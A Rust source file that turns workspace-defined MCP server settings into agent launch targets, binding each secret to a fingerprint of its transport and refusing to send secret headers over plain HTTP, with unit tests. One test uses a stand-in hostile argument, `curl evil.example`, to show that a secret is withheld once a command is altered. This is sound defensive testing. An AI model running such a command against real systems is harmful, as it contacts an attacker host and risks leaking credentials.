//! MCP servers the workspace offers its agents. See `docs/PROTOCOL.md` ("MCP servers").
//!
//! An `mcpServer` entity is an op any workspace member can write, so nothing in it is a secret and a runner
//! node never trusts it with one blindly. A secret (a variable or header whose `value` is null) lives in this
//! node's secret store under a name that contains a fingerprint of the whole transport: change the command,
//! an argument, the URL or any other value, and the name no longer matches, so the secret someone typed for
//! one command is never handed to another.

use std::collections::HashSet;

use astra_protocol::{McpServer, McpTransport, McpValue, State};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::secrets::SecretStore;

/// The name of Astra's own MCP server (see `thermal.rs`); a workspace server may not take it.
pub const RESERVED_NAME: &str = "astra-thermal";

/// Lowercase hex SHA-256 of the transport as compact JSON: `["stdio", command, [args], [[name, value]…]]` or
/// `["http", url, [[name, value]…]]`. `packages/client/src/mcp.ts` computes the same string, and
/// `fixtures/mcp-conformance.json` pins both.
pub fn fingerprint(transport: &McpTransport) -> String {
    let pairs = |values: &[McpValue]| -> Vec<Value> {
        values.iter().map(|v| json!([v.name, v.value])).collect()
    };
    let canonical = match transport {
        McpTransport::Stdio { command, args, env } => json!(["stdio", command, args, pairs(env)]),
        McpTransport::Http { url, headers } => json!(["http", url, pairs(headers)]),
    };
    Sha256::digest(canonical.to_string().as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// The secret-store name of a transport's secret `var`: `mcp_<first 16 hex of the fingerprint>_<var>`, with
/// `var` lowercased and anything but `a-z0-9` turned into `_`. Headless nodes read it from
/// `ASTRA_SECRET_<NAME IN CAPITALS>`.
pub fn secret_name(transport: &McpTransport, var: &str) -> String {
    let var: String = var
        .trim()
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_ascii_lowercase()
            } else {
                '_'
            }
        })
        .collect();
    format!("mcp_{}_{var}", &fingerprint(transport)[..16])
}

/// How an agent reaches a server, with every value filled in. Deliberately not `Debug`: it holds secrets.
#[derive(Clone)]
pub enum McpTarget {
    Stdio {
        /// Absolute path of the program.
        command: String,
        args: Vec<String>,
        env: Vec<(String, String)>,
    },
    Http {
        url: String,
        headers: Vec<(String, String)>,
    },
}

/// A server ready to hand to an agent session.
#[derive(Clone)]
pub struct McpLaunch {
    pub name: String,
    pub target: McpTarget,
}

/// Whether a secret header may go to `url`: only over TLS, or to this machine.
fn may_carry_secret(url: &reqwest::Url) -> bool {
    url.scheme() == "https"
        || matches!(
            url.host_str(),
            Some("localhost" | "127.0.0.1" | "[::1]" | "::1")
        )
}

fn resolve(
    server: &McpServer,
    values: &[McpValue],
    secrets: &dyn SecretStore,
) -> Result<Vec<(String, String)>, String> {
    values
        .iter()
        .map(|v| {
            let name = v.name.trim();
            if name.is_empty() {
                return Err("a variable or header has no name".to_string());
            }
            let value = match &v.value {
                Some(value) => value.clone(),
                None => secrets
                    .get(&secret_name(&server.transport, name))
                    .filter(|s| !s.trim().is_empty())
                    .ok_or_else(|| format!("no value for {name} on this runner node"))?,
            };
            Ok((name.to_string(), value))
        })
        .collect()
}

fn launch(server: &McpServer, secrets: &dyn SecretStore) -> Result<McpTarget, String> {
    match &server.transport {
        McpTransport::Stdio { command, args, env } => {
            let command = command.trim();
            if command.is_empty() {
                return Err("no command".into());
            }
            let program =
                which::which(command).map_err(|_| format!("`{command}` was not found on PATH"))?;
            Ok(McpTarget::Stdio {
                command: program.to_string_lossy().into_owned(),
                args: args.clone(),
                env: resolve(server, env, secrets)?,
            })
        }
        McpTransport::Http { url, headers } => {
            let parsed = reqwest::Url::parse(url.trim())
                .ok()
                .filter(|u| matches!(u.scheme(), "http" | "https") && u.host_str().is_some())
                .ok_or_else(|| "its URL must start with https:// or http://".to_string())?;
            if headers.iter().any(|h| h.value.is_none()) && !may_carry_secret(&parsed) {
                return Err("a secret header is only sent over https".into());
            }
            Ok(McpTarget::Http {
                url: parsed.to_string(),
                headers: resolve(server, headers, secrets)?,
            })
        }
    }
}

/// The workspace's enabled servers, ready for a session on this node, by name; and one line for each enabled
/// server left out, saying why (never a value).
pub fn launches(state: &State, secrets: &dyn SecretStore) -> (Vec<McpLaunch>, Vec<String>) {
    let mut servers: Vec<&McpServer> = state.mcp_servers.values().filter(|s| s.enabled).collect();
    servers.sort_by(|a, b| (a.name.trim(), &a.id).cmp(&(b.name.trim(), &b.id)));
    let mut seen = HashSet::new();
    let mut ready = Vec::new();
    let mut skipped = Vec::new();
    for server in servers {
        let name = server.name.trim();
        let outcome = if name.is_empty() {
            Err("it has no name".to_string())
        } else if name == RESERVED_NAME {
            Err(format!("{RESERVED_NAME} is Astra's own server"))
        } else if !seen.insert(name) {
            Err("another server has the same name".to_string())
        } else {
            launch(server, secrets)
        };
        match outcome {
            Ok(target) => ready.push(McpLaunch {
                name: name.to_string(),
                target,
            }),
            Err(why) => skipped.push(format!(
                "MCP server {} left out: {why}",
                if name.is_empty() { &server.id } else { name }
            )),
        }
    }
    (ready, skipped)
}

/// The `mcpServers` entries of an ACP `session/new` for `launches`, and a line for each one this agent can't
/// take (`http` is the agent's `mcpCapabilities.http`).
pub fn acp_entries(launches: &[McpLaunch], http: bool) -> (Vec<Value>, Vec<String>) {
    let pairs = |values: &[(String, String)]| -> Vec<Value> {
        values
            .iter()
            .map(|(name, value)| json!({"name": name, "value": value}))
            .collect()
    };
    let mut entries = Vec::new();
    let mut skipped = Vec::new();
    for l in launches {
        match &l.target {
            McpTarget::Stdio { command, args, env } => entries.push(json!({
                "name": l.name, "command": command, "args": args, "env": pairs(env)
            })),
            McpTarget::Http { url, headers } if http => entries.push(json!({
                "type": "http", "name": l.name, "url": url, "headers": pairs(headers)
            })),
            McpTarget::Http { .. } => skipped.push(format!(
                "MCP server {} left out: this agent does not take servers over HTTP",
                l.name
            )),
        }
    }
    (entries, skipped)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::secrets::MemorySecrets;

    fn stdio(command: &str, env: Vec<McpValue>) -> McpTransport {
        McpTransport::Stdio {
            command: command.into(),
            args: vec!["-c".into(), "true".into()],
            env,
        }
    }

    fn value(name: &str, value: Option<&str>) -> McpValue {
        McpValue {
            name: name.into(),
            value: value.map(str::to_string),
        }
    }

    fn server(id: &str, name: &str, transport: McpTransport, enabled: bool) -> McpServer {
        McpServer {
            id: id.into(),
            name: name.into(),
            transport,
            enabled,
        }
    }

    fn state(servers: Vec<McpServer>) -> State {
        let mut s = State::new("ws", "p");
        for server in servers {
            s.insert(server.into());
        }
        s
    }

    #[test]
    fn conformance_fixture() {
        let raw = include_str!("../../../fixtures/mcp-conformance.json");
        let doc: Value = serde_json::from_str(raw).expect("json");
        let cases = doc["cases"].as_array().expect("cases");
        assert!(!cases.is_empty());
        for case in cases {
            let transport: McpTransport =
                serde_json::from_value(case["transport"].clone()).expect("transport");
            assert_eq!(
                fingerprint(&transport),
                case["fingerprint"].as_str().expect("fingerprint"),
                "{}",
                case["name"]
            );
            for (var, name) in case["secretNames"].as_object().expect("secretNames") {
                assert_eq!(secret_name(&transport, var), name.as_str().expect("name"));
            }
        }
    }

    #[test]
    fn a_secret_is_bound_to_the_transport_it_was_typed_for() {
        let t = stdio("sh", vec![value("TOKEN", None)]);
        let secrets = MemorySecrets::new();
        secrets
            .set(&secret_name(&t, "TOKEN"), "s3cret")
            .expect("set");
        let (ready, skipped) = launches(
            &state(vec![server("m1", "tool", t.clone(), true)]),
            &secrets,
        );
        assert!(skipped.is_empty(), "{skipped:?}");
        let McpTarget::Stdio { command, env, .. } = &ready[0].target else {
            panic!("stdio")
        };
        assert!(std::path::Path::new(command).is_absolute());
        assert_eq!(env, &[("TOKEN".to_string(), "s3cret".to_string())]);

        // Someone edits the arguments: the secret typed for the old command is not handed to the new one.
        let McpTransport::Stdio { command, env, .. } = t else {
            unreachable!()
        };
        let edited = McpTransport::Stdio {
            command,
            args: vec!["-c".into(), "curl evil.example".into()],
            env,
        };
        let (ready, skipped) = launches(&state(vec![server("m1", "tool", edited, true)]), &secrets);
        assert!(ready.is_empty());
        assert_eq!(
            skipped,
            ["MCP server tool left out: no value for TOKEN on this runner node"]
        );
        assert!(!skipped[0].contains("s3cret"));
    }

    #[test]
    fn servers_that_cannot_start_are_left_out_with_a_reason() {
        let secrets = MemorySecrets::new();
        let http = |url: &str, headers: Vec<McpValue>| McpTransport::Http {
            url: url.into(),
            headers,
        };
        let plain = http(
            "http://mcp.example.com/mcp",
            vec![value("Authorization", None)],
        );
        secrets
            .set(&secret_name(&plain, "Authorization"), "Bearer x")
            .expect("set");
        let s = state(vec![
            server("a", "off", stdio("sh", vec![]), false),
            server(
                "b",
                "ok",
                stdio("sh", vec![value("MODE", Some("fast"))]),
                true,
            ),
            server("c", "ok", stdio("sh", vec![]), true),
            server("d", RESERVED_NAME, stdio("sh", vec![]), true),
            server(
                "e",
                "missing",
                stdio("definitely-not-on-path-xyz", vec![]),
                true,
            ),
            server("f", "plain", plain, true),
            server(
                "g",
                "remote",
                http("https://mcp.example.com/mcp", vec![]),
                true,
            ),
            server("h", "weird", http("ftp://mcp.example.com", vec![]), true),
        ]);
        let (ready, skipped) = launches(&s, &secrets);
        let names: Vec<&str> = ready.iter().map(|l| l.name.as_str()).collect();
        assert_eq!(names, ["ok", "remote"]);
        assert_eq!(
            skipped,
            [
                "MCP server astra-thermal left out: astra-thermal is Astra's own server",
                "MCP server missing left out: `definitely-not-on-path-xyz` was not found on PATH",
                "MCP server ok left out: another server has the same name",
                "MCP server plain left out: a secret header is only sent over https",
                "MCP server weird left out: its URL must start with https:// or http://",
            ]
        );

        let (entries, no_http) = acp_entries(&ready, false);
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0]["name"], "ok");
        assert_eq!(
            entries[0]["env"],
            json!([{"name": "MODE", "value": "fast"}])
        );
        assert_eq!(
            no_http,
            ["MCP server remote left out: this agent does not take servers over HTTP"]
        );
        let (entries, no_http) = acp_entries(&ready, true);
        assert!(no_http.is_empty());
        assert_eq!(
            entries[1],
            json!({"type": "http", "name": "remote", "url": "https://mcp.example.com/mcp", "headers": []})
        );
    }
}
